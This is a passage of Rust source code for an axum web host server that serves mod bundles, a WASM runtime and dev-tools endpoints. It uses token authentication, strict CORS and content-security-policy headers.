//! Rust 内置 Web 宿主服务（axum + WebSocket）：
//! - 薄协议适配层：所有 `v1.*` RPC 直接委派给 `ewe-core::HostRegistry`，与 Desktop 共享同一套实现；
//! - 复用 `ewe-shell` 跨端 Bundler（`WebModRegistry`）编译真实 Mod（`mods/*` 与 `frame/*`），
//!   并在浏览器端通过官方 `nsh-platform-web`（完整 `browser` WASM 运行时）直接渲染，
//!   同时通过 `ewe/ui` 统一管理组件暴露面与视觉主题；
//! - 默认从编译期内嵌的 `assets/web/` 提供页面与官方 NSH 运行时资源，传 `--web-dir <dir>` 时支持磁盘热调试；
//! - 安全加固：绑定非 loopback 地址时强制要求 Bearer / `?token=` 鉴权、收紧 CORS，并在服务端执行 Mod 能力白名单校验。

pub mod mods;
pub mod runtime_builder;

use crate::context::PlatformContext;
use crate::web::mods::WebModRegistry;
use anyhow::Result;
use axum::{
    Json, Router,
    body::Body,
    extract::{
        Path as AxumPath, Query, State,
        ws::{Message, WebSocket, WebSocketUpgrade},
    },
    http::{HeaderMap, HeaderValue, StatusCode, header},
    response::{Html, IntoResponse, Response},
    routing::{get, post},
};
use ewe_core::{
    copy_store::{CopyId, fnv1a64},
    host::{
        CommandInvocation, host_events, host_methods, is_host_method_allowed,
        uses_redacted_agent_projection,
    },
};
use ewe_shell::{
    devtools::{HostCallOutcome, Observations, Slot, block_path},
    gateway::{DevToolsPanelProvider, GatewayCallRequest, ModSessionGateway, WebEventCursor},
};
use flate2::read::GzDecoder;
use serde::Deserialize;
use serde_json::{Value, json};
use std::collections::HashMap;
use std::fs;
use std::io::Read;
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use tower_http::{
    cors::{AllowOrigin, CorsLayer},
    services::ServeDir,
};

const EMBEDDED_INDEX_HTML: &str = include_str!("../../../../assets/web/index.html");
const EMBEDDED_MOD_FRAME_HTML: &str = include_str!("../../../../assets/web/mod-frame.html");
const EMBEDDED_DEV_PREVIEW_HTML: &str = include_str!("../../../../assets/web/dev-preview.html");

#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_WASM_GZ: &[u8] = include_bytes!("../../../../assets/web/nsh/nsh.wasm.gz");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_JS: &str = include_str!("../../../../assets/web/nsh/nsh.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_RUNTIME_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/runtime.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_BOOTSTRAP_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/bootstrap.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_PAGE_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/page.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_REALM_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/realm.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_LOADER_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/loader.js");
#[cfg(feature = "embed-web-wasm")]
const EMBEDDED_NSH_BROWSER_WEB_BRIDGE_JS: &str =
    include_str!("../../../../assets/web/nsh/browser/web-bridge.js");

use ewe_devtools::preview::{PreviewHub, PreviewReceipt, PreviewUiReply};

struct WebRuntimeProbe;

impl ewe_devtools::WebRuntimeHook for WebRuntimeProbe {
    fn runtime_search_dirs(&self, cache_dir: &Path, public_dir: Option<&Path>) -> Vec<PathBuf> {
        nsh_runtime_search_dirs(cache_dir, public_dir)
    }

    fn browser_js_files(&self) -> &'static [&'static str] {
        runtime_builder::OFFICIAL_BROWSER_JS_FILES
    }

    fn is_ready(&self, cache_dir: &Path, public_dir: Option<&Path>) -> bool {
        is_web_runtime_ready(cache_dir, public_dir)
    }
}
#[derive(Clone)]
struct WebState {
    ctx: PlatformContext,
    gateway: Arc<ModSessionGateway>,
    mods: Arc<WebModRegistry>,
    web_dir: Option<PathBuf>,
    bound_addr: Option<SocketAddr>,
    required_token: Option<String>,
    runtime_ready_tx: tokio::sync::broadcast::Sender<()>,
    dev: Option<DevWebState>,
}

fn build_web_gateway(ctx: &PlatformContext, dev: Option<&DevWebState>) -> Arc<ModSessionGateway> {
    let provider: DevToolsPanelProvider = {
        let ctx = ctx.clone();
        let shared = dev.map(|d| d.shared.clone());
        Arc::new(move || web_devtools_panel_snapshot(&ctx, shared.as_deref()))
    };
    Arc::new(ModSessionGateway::new(ctx.gateway_context(), Some(provider)))
}

#[derive(Clone)]
struct DevWebState {
    addr: SocketAddr,
    obs: Arc<Mutex<Observations>>,
    previews: Arc<PreviewHub>,
    shared: Arc<ewe_devtools::SharedDevTools>,
    /// 仅注入顶层受信任外壳 HTML 的随机一次性会话令牌，供 `/__dev/shell/*` 鉴权（绝不暴露给 iframe 或普通 Mod）。
    shell_nonce: String,
}

fn generate_shell_nonce() -> String {
    let mut bytes = [0u8; 32];
    if getrandom::fill(&mut bytes).is_ok() {
        bytes.iter().map(|b| format!("{b:02x}")).collect()
    } else {
        format!("{}{}", ulid::Ulid::new(), ulid::Ulid::new())
    }
}

fn verify_shell_trust_headers(headers: &HeaderMap, dev: &DevWebState) -> bool {
    if !is_dev_loopback_host(headers, &dev.addr) {
        return false;
    }
    let Some(nonce) = headers
        .get("x-ewe-shell-nonce")
        .and_then(|v| v.to_str().ok())
    else {
        return false;
    };
    if !ct_eq(nonce, &dev.shell_nonce) {
        return false;
    }
    if let Some(sfs) = headers.get("sec-fetch-site").and_then(|v| v.to_str().ok()) {
        if sfs != "same-origin" {
            return false;
        }
    }
    if let Some(origin) = headers.get(header::ORIGIN).and_then(|v| v.to_str().ok()) {
        let port = dev.addr.port();
        let ok = origin == format!("http://127.0.0.1:{port}")
            || origin == format!("http://localhost:{port}")
            || origin == format!("http://[::1]:{port}");
        if !ok {
            return false;
        }
    }
    true
}

#[derive(Debug, Deserialize)]
struct WsCallFrame {
    #[serde(rename = "callId")]
    call_id: String,
    method: String,
    #[serde(default)]
    data: Value,
    #[serde(default, rename = "modKey")]
    mod_key: Option<String>,
    #[serde(default, rename = "copyId")]
    copy_id: Option<String>,
}

#[derive(Debug, Deserialize)]
struct UpdateLayoutRequest {
    raw: String,
}

fn ct_eq(a: &str, b: &str) -> bool {
    let (ab, bb) = (a.as_bytes(), b.as_bytes());
    if ab.len() != bb.len() {
        return false;
    }
    let mut diff = 0u8;
    for (&x, &y) in ab.iter().zip(bb.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn is_authorized(
    required_token: Option<&str>,
    headers: &HeaderMap,
    query: &HashMap<String, String>,
) -> bool {
    let Some(expected) = required_token else {
        return true;
    };
    if let Some(auth) = headers
        .get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
    {
        if let Some(tok) = auth.strip_prefix("Bearer ").map(str::trim) {
            if ct_eq(tok, expected) {
                return true;
            }
        }
    }
    query
        .get("token")
        .map(String::as_str)
        .is_some_and(|tok| ct_eq(tok, expected))
}

fn is_request_host_allowed(state: &WebState, headers: &HeaderMap) -> bool {
    match state.bound_addr {
        Some(addr) if addr.ip().is_loopback() => is_dev_loopback_host(headers, &addr),
        _ => true,
    }
}

fn unauthorized_response() -> Response {
    (
        StatusCode::UNAUTHORIZED,
        Json(
            json!({ "ok": false, "error": "unauthorized: valid bearer token or ?token= required" }),
        ),
    )
        .into_response()
}

fn read_text_with_fallback(web_dir: Option<&Path>, rel: &str, embedded: &'static str) -> String {
    if let Some(dir) = web_dir {
        let p = dir.join(rel);
        if let Ok(content) = fs::read_to_string(&p) {
            return content;
        }
    }
    embedded.to_string()
}

fn public_js_response(content: String) -> Response {
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/javascript; charset=utf-8")
        .header(header::CACHE_CONTROL, "public, max-age=86400")
        // 公开静态引擎脚本（不含任何用户数据或凭证），允许 sandbox="allow-scripts" (Origin: null) 加载
        .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")
        .body(Body::from(content))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

fn build_router(
    ctx: PlatformContext,
    mods: Arc<WebModRegistry>,
    web_dir: Option<PathBuf>,
    bound_addr: SocketAddr,
    required_token: Option<String>,
    is_loopback: bool,
    dev: Option<DevWebState>,
) -> Router {
    mods.start_watcher();

    let (runtime_ready_tx, _) = tokio::sync::broadcast::channel(16);
    let search_dirs = nsh_runtime_search_dirs(&ctx.cache_dir, web_dir.as_deref());
    let _ = runtime_builder::ensure_web_runtime_auto(
        &search_dirs,
        &ctx.cache_dir,
        runtime_ready_tx.clone(),
    );

    let gateway = build_web_gateway(&ctx, dev.as_ref());
    let state = WebState {
        ctx,
        gateway,
        mods,
        web_dir: web_dir.clone(),
        bound_addr: Some(bound_addr),
        required_token,
        runtime_ready_tx,
        dev,
    };
    let base = Router::new()
        .route("/api/health", get(api_health))
        .route("/api/state", get(api_state))
        .route("/api/command", post(api_command))
        .route("/api/layout", post(api_update_layout))
        .route("/api/mods", get(api_mods_list))
        .route("/api/mods/{*key}", get(api_mod_bundle))
        .route("/nsh/nsh.wasm", get(serve_nsh_wasm))
        .route("/nsh/nsh.js", get(serve_nsh_js))
        .route("/nsh/browser/{file}", get(serve_nsh_browser_js))
        .route("/mod-frame.html", get(serve_mod_frame))
        .route("/ws", get(ws_handler))
        .route("/__dev/preview.html", get(serve_dev_preview_html))
        .route("/__dev/preview.bundle.js", get(serve_dev_preview_bundle))
        .route("/__dev/preview.state", post(serve_dev_preview_state))
        .route("/__dev/preview.cmd", get(serve_dev_preview_cmd))
        .route("/__dev/shell/approvals", get(serve_dev_shell_approvals))
        .route("/__dev/shell/decide", post(serve_dev_shell_decide))
        .route(
            "/__dev/shell/agent-grant",
            post(serve_dev_shell_agent_grant),
        )
        .route("/__dev/shell/trust", post(serve_dev_shell_trust));

    let app = match web_dir {
        Some(dir) => base
            .route("/", get(embedded_index))
            .route("/index.html", get(embedded_index))
            .fallback_service(ServeDir::new(dir).append_index_html_on_directories(true)),
        None => base
            .route("/", get(embedded_index))
            .route("/index.html", get(embedded_index)),
    };

    // 非 loopback 绑定禁止 permissive CORS；loopback 仅精确放行当前端口的本机来源（防止 localhost.evil.com 前缀绕过）
    let port = bound_addr.port();
    let cors = if is_loopback {
        CorsLayer::new()
            .allow_origin(AllowOrigin::predicate(move |origin, _| {
                let s = origin.to_str().unwrap_or("");
                s == format!("http://127.0.0.1:{port}")
                    || s == format!("http://localhost:{port}")
                    || s == format!("http://[::1]:{port}")
                    || (port == 80
                        && matches!(s, "http://127.0.0.1" | "http://localhost" | "http://[::1]"))
            }))
            .allow_methods(tower_http::cors::Any)
            .allow_headers(tower_http::cors::Any)
    } else {
        CorsLayer::new()
    };

    app.layer(cors).with_state(state)
}

pub async fn serve_with_devtools_and_ready(
    addr: SocketAddr,
    ctx: PlatformContext,
    web_dir: Option<PathBuf>,
    auth_token: Option<String>,
    devtools: bool,
    on_ready: Option<Box<dyn FnOnce(SocketAddr) + Send>>,
) -> Result<()> {
    serve_inner(addr, ctx, web_dir, auth_token, devtools, None, on_ready).await
}

/// 生成强随机鉴权令牌（256-bit CSPRNG，不写入磁盘）。
#[doc(hidden)]
pub fn generate_internal_web_token() -> Result<String> {
    let mut raw = [0u8; 32];
    getrandom::fill(&mut raw).map_err(|e| anyhow::anyhow!("生成随机鉴权令牌失败: {e}"))?;
    let mut tok = String::with_capacity("ewe_".len() + 64);
    tok.push_str("ewe_");
    for b in raw {
        tok.push_str(&format!("{b:02x}"));
    }
    Ok(tok)
}

/// 在桌面+Web 同进程模式下预先绑定端口并挂载到同一个 `SharedDevTools` 服务（消除后台启动竞态）。
#[cfg(feature = "desktop")]
#[doc(hidden)]
pub async fn bind_with_shared_devtools(
    addr: SocketAddr,
    ctx: PlatformContext,
    web_dir: Option<PathBuf>,
    auth_token: Option<String>,
    shared_devtools: Option<Arc<ewe_devtools::SharedDevTools>>,
    internal_preview_only: bool,
) -> Result<(tokio::net::TcpListener, SocketAddr, Router)> {
    let devtools = shared_devtools.is_some();
    let (listener, bound_addr, app, _owned) = prepare_web_server(
        addr,
        ctx,
        web_dir,
        auth_token,
        devtools,
        internal_preview_only,
        shared_devtools,
    )
    .await?;
    Ok((listener, bound_addr, app))
}

async fn serve_inner(
    addr: SocketAddr,
    ctx: PlatformContext,
    web_dir: Option<PathBuf>,
    auth_token: Option<String>,
    devtools: bool,
    shared_devtools: Option<Arc<ewe_devtools::SharedDevTools>>,
    on_ready: Option<Box<dyn FnOnce(SocketAddr) + Send>>,
) -> Result<()> {
    let (listener, bound_addr, app, _owned_devtools) = prepare_web_server(
        addr,
        ctx,
        web_dir,
        auth_token,
        devtools,
        false,
        shared_devtools,
    )
    .await?;
    if let Some(cb) = on_ready {
        cb(bound_addr);
    }
    axum::serve(listener, app).await?;
    Ok(())
}

type PreparedWebServer = (
    tokio::net::TcpListener,
    SocketAddr,
    Router,
    Option<Arc<ewe_devtools::SharedDevTools>>,
);

async fn prepare_web_server(
    addr: SocketAddr,
    ctx: PlatformContext,
    web_dir: Option<PathBuf>,
    auth_token: Option<String>,
    devtools: bool,
    internal_preview_only: bool,
    shared_devtools: Option<Arc<ewe_devtools::SharedDevTools>>,
) -> Result<PreparedWebServer> {
    let is_loopback = addr.ip().is_loopback();
    anyhow::ensure!(
        !devtools || is_loopback,
        "DevTools 仅支持 loopback 地址（如 127.0.0.1）"
    );
    let required_token = match auth_token.filter(|t| !t.trim().is_empty()) {
        Some(tok) => Some(tok),
        None if !is_loopback => {
            let generated = generate_internal_web_token()?;
            log::warn!(
                "[web-security] 监听非 loopback 地址 {addr} 且未配置 --web-token / EWE_WEB_TOKEN，已自动生成一次性访问令牌: {generated}"
            );
            Some(generated)
        }
        None => None,
    };

    let listener = tokio::net::TcpListener::bind(addr).await?;
    let addr = listener.local_addr()?;
    let owned_devtools = if shared_devtools.is_none() && devtools {
        Some(ewe_devtools::start_shared(
            ctx.dev_context(),
            "web",
            web_dir.clone(),
        )?)
    } else {
        None
    };
    let active_devtools = shared_devtools.as_ref().or(owned_devtools.as_ref());
    let dev = active_devtools.map(|shared| DevWebState {
        addr,
        obs: shared.obs.clone(),
        previews: shared.previews.clone(),
        shared: shared.clone(),
        shell_nonce: generate_shell_nonce(),
    });

    let mods = WebModRegistry::with_observations(
        ctx.user_mods_dir.clone(),
        ctx.user_frame_dir.clone(),
        if ctx.dev_defaults {
            ctx.state_dir.clone()
        } else {
            ctx.cache_dir.clone()
        },
        dev.as_ref().map(|d| d.obs.clone()),
    );
    // 注册已获信任项目的 `.ewe/mods` 叠加目录（只读、不覆盖用户同名 Mod）
    for extra_root in ctx.trust.lock().unwrap().trusted_mod_roots() {
        mods.add_extra_mod_root(extra_root);
    }
    if let Some(shared) = active_devtools {
        shared.attach_web(
            mods.clone(),
            Arc::new(WebRuntimeProbe),
            web_dir.clone(),
            addr,
        );
    }
    let app = build_router(
        ctx,
        mods,
        web_dir.clone(),
        addr,
        required_token.clone(),
        is_loopback,
        dev,
    );
    if internal_preview_only {
        log::info!(
            "桌面 DevTools 内置 loopback 预览服务已启动: http://{addr}（仅限本机内部预览，已启用随机鉴权）"
        );
    } else {
        let token_hint = match &required_token {
            Some(tok) => format!("，浏览器访问链接: http://{addr}/?token={tok}"),
            None => "（仅本机免鉴权）".to_string(),
        };
        match &web_dir {
            Some(dir) => log::info!(
                "ewe web 服务已启动: http://{}（静态目录: {}）{}",
                addr,
                dir.display(),
                token_hint
            ),
            None => log::info!(
                "ewe web 服务已启动: http://{}（使用内嵌 nsh-platform-web 运行时与实时 Mod 编译服务）{}",
                addr,
                token_hint
            ),
        }
    }
    Ok((listener, addr, app, owned_devtools))
}

async fn embedded_index(State(state): State<WebState>, headers: HeaderMap) -> Response {
    let raw = read_text_with_fallback(state.web_dir.as_deref(), "index.html", EMBEDDED_INDEX_HTML);
    let nonce = state
        .dev
        .as_ref()
        .filter(|d| is_dev_loopback_host(&headers, &d.addr))
        .map(|d| d.shell_nonce.as_str())
        .unwrap_or("");
    let html = raw.replace("__EWE_SHELL_NONCE__", nonce);
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/html; charset=utf-8")
        .header(header::CACHE_CONTROL, "no-store")
        .header(header::X_FRAME_OPTIONS, "SAMEORIGIN")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .header(header::REFERRER_POLICY, "no-referrer")
        .header(
            header::CONTENT_SECURITY_POLICY,
            "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; connect-src 'self' ws: wss:; img-src 'self' data: blob:; frame-src 'self'; frame-ancestors 'self'; base-uri 'none'; form-action 'none'",
        )
        .body(Body::from(html))
        .unwrap_or_else(|_| Html(EMBEDDED_INDEX_HTML).into_response())
}

async fn serve_dev_shell_approvals(State(state): State<WebState>, headers: HeaderMap) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !verify_shell_trust_headers(&headers, dev) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let mut payload = dev.shared.pending_approvals_for_host_shell();
    let untrusted = state.ctx.trust.lock().unwrap().pending_untrusted();
    let (active_conv_id, active_dev_grant) = {
        let agents = state.ctx.agents.lock().unwrap();
        let active_id = agents.active_conversation_id().to_string();
        let grant = agents.dev_session_context(&active_id).map(|ctx| {
            json!({
                "sessionId": active_id,
                "viewId": ctx.view_id,
                "blockId": ctx.block_id,
                "scope": ctx.scope,
            })
        });
        (active_id, grant)
    };
    if let Some(obj) = payload.as_object_mut() {
        obj.insert("untrustedProjects".into(), json!(untrusted));
        obj.insert("activeConversationId".into(), json!(active_conv_id));
        obj.insert("activeAgentGrant".into(), json!(active_dev_grant));
    }
    (StatusCode::OK, Json(payload)).into_response()
}

async fn serve_dev_shell_decide(
    State(state): State<WebState>,
    headers: HeaderMap,
    Json(body): Json<Value>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !verify_shell_trust_headers(&headers, dev) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let kind = body["kind"].as_str().unwrap_or_default();
    let code = body["code"].as_str().unwrap_or_default();
    let allow = body["allow"].as_bool().unwrap_or(false);
    match kind {
        "pair" => {
            let ok = dev.shared.decide_pair_from_host(code, allow);
            (StatusCode::OK, Json(json!({ "ok": ok }))).into_response()
        }
        "activate" => {
            if allow {
                match dev.shared.confirm_activation_from_host(code).await {
                    Ok(res) => {
                        (StatusCode::OK, Json(json!({ "ok": true, "result": res }))).into_response()
                    }
                    Err(err) => (
                        StatusCode::CONFLICT,
                        Json(json!({ "ok": false, "error": err })),
                    )
                        .into_response(),
                }
            } else {
                let ok = dev.shared.reject_activation_from_host(code);
                (StatusCode::OK, Json(json!({ "ok": ok }))).into_response()
            }
        }
        "rollback" => match dev.shared.rollback_last_from_host() {
            Ok(res) => (StatusCode::OK, Json(json!({ "ok": true, "result": res }))).into_response(),
            Err(err) => (
                StatusCode::CONFLICT,
                Json(json!({ "ok": false, "error": err })),
            )
                .into_response(),
        },
        "revoke_all" => {
            dev.shared.revoke_all_from_host();
            (StatusCode::OK, Json(json!({ "ok": true }))).into_response()
        }
        _ => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": "invalid_kind" })),
        )
            .into_response(),
    }
}

async fn serve_dev_shell_agent_grant(
    State(state): State<WebState>,
    headers: HeaderMap,
    Json(body): Json<Value>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !verify_shell_trust_headers(&headers, dev) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let action = body["action"].as_str().unwrap_or_default();
    let session_id = body["sessionId"].as_str().unwrap_or_default();
    match action {
        "grant" => {
            let view_id = body["viewId"].as_str().unwrap_or_default();
            let block_id = body["blockId"].as_str().unwrap_or("toolbox");
            let scope = body["scope"]
                .as_str()
                .unwrap_or("inspect,draft,preview,capture");
            match dev
                .shared
                .grant_agent_session_from_host(session_id, view_id, block_id, scope)
            {
                Ok(handle) => (
                    StatusCode::OK,
                    Json(json!({
                        "ok": true,
                        "grantId": handle.grant_id,
                        "sessionId": handle.session_id,
                        "viewId": handle.view_id,
                        "blockId": handle.block_id,
                        "scope": handle.scope,
                        "expiresInSecs": handle.expires_in_secs,
                    })),
                )
                    .into_response(),
                Err(err) => (
                    StatusCode::BAD_REQUEST,
                    Json(json!({ "ok": false, "error": err.to_string() })),
                )
                    .into_response(),
            }
        }
        "revoke" => {
            let ok = dev.shared.revoke_agent_session_from_host(session_id);
            (StatusCode::OK, Json(json!({ "ok": ok }))).into_response()
        }
        _ => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": "invalid_action" })),
        )
            .into_response(),
    }
}

async fn serve_dev_shell_trust(
    State(state): State<WebState>,
    headers: HeaderMap,
    Json(body): Json<Value>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !verify_shell_trust_headers(&headers, dev) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let action = body["action"].as_str().unwrap_or_default();
    let Some(root_str) = body["root"].as_str().filter(|s| !s.is_empty()) else {
        return (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": "missing_root" })),
        )
            .into_response();
    };
    let root = PathBuf::from(root_str);
    match action {
        "approve" => {
            let digest = body["digest"].as_str().unwrap_or_default();
            let caps: Vec<String> = body["capabilities"]
                .as_array()
                .map(|arr| {
                    arr.iter()
                        .filter_map(Value::as_str)
                        .map(str::to_string)
                        .collect()
                })
                .unwrap_or_else(|| vec!["bots".to_string(), "mods".to_string()]);
            match state
                .ctx
                .trust
                .lock()
                .unwrap()
                .approve(&root, digest, caps.clone())
            {
                Ok(rec) => {
                    if caps.iter().any(|c| c == "bots") {
                        let mut bots = state.ctx.bots.lock().unwrap();
                        bots.load_dir(&rec.root.join(".agents/bots"), "workspace");
                        bots.sync_snapshot(&mut state.ctx.snapshots.lock().unwrap());
                        state.ctx.agents.lock().unwrap().sync_bot_policies(&bots);
                    }
                    if caps.iter().any(|c| c == "mods") {
                        let mods_dir = rec.root.join(".ewe/mods");
                        if mods_dir.is_dir() {
                            state.mods.add_extra_mod_root(mods_dir);
                        }
                    }
                    state.ctx.notify_state_changed();
                    (StatusCode::OK, Json(json!({ "ok": true, "record": rec }))).into_response()
                }
                Err(err) => (
                    StatusCode::INTERNAL_SERVER_ERROR,
                    Json(json!({ "ok": false, "error": err.to_string() })),
                )
                    .into_response(),
            }
        }
        "revoke" => match state.ctx.trust.lock().unwrap().revoke(&root) {
            Ok(removed) => {
                if removed {
                    let canon = root.canonicalize().unwrap_or(root.clone());
                    state.mods.remove_extra_mod_root(&canon.join(".ewe/mods"));
                    let mut bots = state.ctx.bots.lock().unwrap();
                    bots.remove_by_source("workspace");
                    bots.sync_snapshot(&mut state.ctx.snapshots.lock().unwrap());
                    state.ctx.agents.lock().unwrap().sync_bot_policies(&bots);
                }
                state.ctx.notify_state_changed();
                (StatusCode::OK, Json(json!({ "ok": removed }))).into_response()
            }
            Err(err) => (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(json!({ "ok": false, "error": err.to_string() })),
            )
                .into_response(),
        },
        _ => (
            StatusCode::BAD_REQUEST,
            Json(json!({ "ok": false, "error": "invalid_action" })),
        )
            .into_response(),
    }
}

fn sanitize_host_for_csp(headers: &HeaderMap) -> Option<String> {
    let host = headers
        .get(header::HOST)
        .and_then(|v| v.to_str().ok())
        .map(str::trim)?;
    if host.is_empty()
        || host.len() > 253
        || !host
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':' | b'[' | b']'))
    {
        return None;
    }
    Some(host.to_string())
}

async fn serve_mod_frame(State(state): State<WebState>, headers: HeaderMap) -> Response {
    let html = read_text_with_fallback(
        state.web_dir.as_deref(),
        "mod-frame.html",
        EMBEDDED_MOD_FRAME_HTML,
    );
    // sandbox="allow-scripts" 的 iframe 为 opaque origin (null)，需显式放行宿主 `/nsh/` 静态运行时并阻断 `/api/*`、`/ws` 与外网。
    let nsh_sources = match sanitize_host_for_csp(&headers) {
        Some(host) => format!("http://{host}/nsh/ https://{host}/nsh/"),
        None => "'self'".to_string(),
    };
    let csp = format!(
        "default-src 'none'; script-src {nsh_sources} 'unsafe-inline' blob: 'wasm-unsafe-eval'; style-src 'unsafe-inline'; connect-src {nsh_sources} blob:; img-src data: blob:; font-src data: {nsh_sources}; base-uri 'none'; form-action 'none'; frame-ancestors 'self'"
    );
    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/html; charset=utf-8")
        .header(header::X_FRAME_OPTIONS, "SAMEORIGIN")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .header(header::REFERRER_POLICY, "no-referrer")
        .header(header::CONTENT_SECURITY_POLICY, csp)
        .body(Body::from(html))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

fn is_dev_loopback_host(headers: &HeaderMap, addr: &SocketAddr) -> bool {
    let host = headers
        .get(header::HOST)
        .and_then(|v| v.to_str().ok())
        .unwrap_or_default();
    host == addr.to_string()
        || host == format!("localhost:{}", addr.port())
        || host == format!("127.0.0.1:{}", addr.port())
        || host == format!("[::1]:{}", addr.port())
        || (addr.port() == 80 && matches!(host, "localhost" | "127.0.0.1" | "[::1]"))
}

/// 检查官方 `nsh-platform-web` Web 运行时是否已就绪（仍在后台构建或缺失资产时返回 `false`）。
pub(crate) fn is_web_runtime_ready(cache_dir: &Path, web_dir: Option<&Path>) -> bool {
    if runtime_builder::is_runtime_building() {
        return false;
    }
    #[cfg(feature = "embed-web-wasm")]
    {
        let _ = (cache_dir, web_dir);
        true
    }
    #[cfg(not(feature = "embed-web-wasm"))]
    {
        nsh_runtime_search_dirs(cache_dir, web_dir)
            .iter()
            .any(|dir| runtime_builder::is_runtime_dir_complete(dir))
    }
}

fn is_valid_preview_ticket(ticket: &str) -> bool {
    ticket.len() == 48
        && ticket
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

fn escape_json_for_script_tag(value: &Value) -> String {
    value
        .to_string()
        .replace('&', "\\u0026")
        .replace('<', "\\u003c")
        .replace('>', "\\u003e")
        .replace('\u{2028}', "\\u2028")
        .replace('\u{2029}', "\\u2029")
}

async fn serve_dev_preview_html(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !is_dev_loopback_host(&headers, &dev.addr) {
        return StatusCode::FORBIDDEN.into_response();
    }
    if !is_web_runtime_ready(&state.ctx.cache_dir, state.web_dir.as_deref()) {
        return (
            StatusCode::SERVICE_UNAVAILABLE,
            [
                (header::CONTENT_TYPE, "text/plain; charset=utf-8"),
                (header::CACHE_CONTROL, "no-store"),
            ],
            "runtime_not_ready",
        )
            .into_response();
    }
    let Some(ticket) = query
        .get("ticket")
        .map(String::as_str)
        .filter(|t| is_valid_preview_ticket(t))
    else {
        return (
            StatusCode::UNAUTHORIZED,
            [(header::CACHE_CONTROL, "no-store")],
            "invalid preview ticket",
        )
            .into_response();
    };
    let Some(payload) = dev.previews.take_standalone_html(ticket) else {
        return (
            StatusCode::UNAUTHORIZED,
            [(header::CACHE_CONTROL, "no-store")],
            "expired or consumed preview ticket",
        )
            .into_response();
    };

    let cfg = json!({
        "previewId": payload.preview_id,
        "modKey": payload.mod_key,
        "modId": payload.mod_id,
        "revision": payload.revision,
        "loadId": payload.load_id,
        "declaredCaps": payload.declared_caps,
        "bundleUrl": format!("/__dev/preview.bundle.js?ticket={ticket}"),
        "stateUrl": format!("/__dev/preview.state?ticket={ticket}"),
        "cmdUrl": format!("/__dev/preview.cmd?ticket={ticket}"),
        "nshBase": "/nsh",
        "fixture": {
            "name": payload.fixture_name,
            "agent": payload.agent,
            "theme": payload.theme,
        },
    });
    let template = read_text_with_fallback(
        state.web_dir.as_deref(),
        "dev-preview.html",
        EMBEDDED_DEV_PREVIEW_HTML,
    );
    let html = template.replace("__EWE_PREVIEW_CONFIG__", &escape_json_for_script_tag(&cfg));

    Response::builder()
        .status(StatusCode::OK)
        .header(header::CONTENT_TYPE, "text/html; charset=utf-8")
        .header(header::CACHE_CONTROL, "no-store")
        .header(header::REFERRER_POLICY, "no-referrer")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .header(
            header::CONTENT_SECURITY_POLICY,
            "default-src 'none'; script-src 'self' 'unsafe-inline' blob: 'wasm-unsafe-eval'; style-src 'unsafe-inline'; connect-src 'self' blob:; img-src data: blob:; frame-src 'self' about: blob:; base-uri 'none'; form-action 'none'",
        )
        .body(Body::from(html))
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response())
}

async fn serve_dev_preview_bundle(
    State(state): State<WebState>,
    headers: HeaderMap,
    Query(query): Query<HashMap<String, String>>,
) -> Response {
    let Some(dev) = &state.dev else {
        return StatusCode::NOT_FOUND.into_response();
    };
    if !is_dev_loopback_host(&headers, &dev.addr) {
        return StatusCode::FORBIDDEN.into_response();
    }
    let Some(ticket) = query
        .get("ticket")
        .map(String::as_str)
        .filter(|t| is_valid_preview_ticket(t))
    else {
        return (
            StatusCode::UNAUTHORIZED,
            [(header::CACHE_CONTROL, "no-store")],
            "invalid preview ticket",
        )
            .into_response();
    };
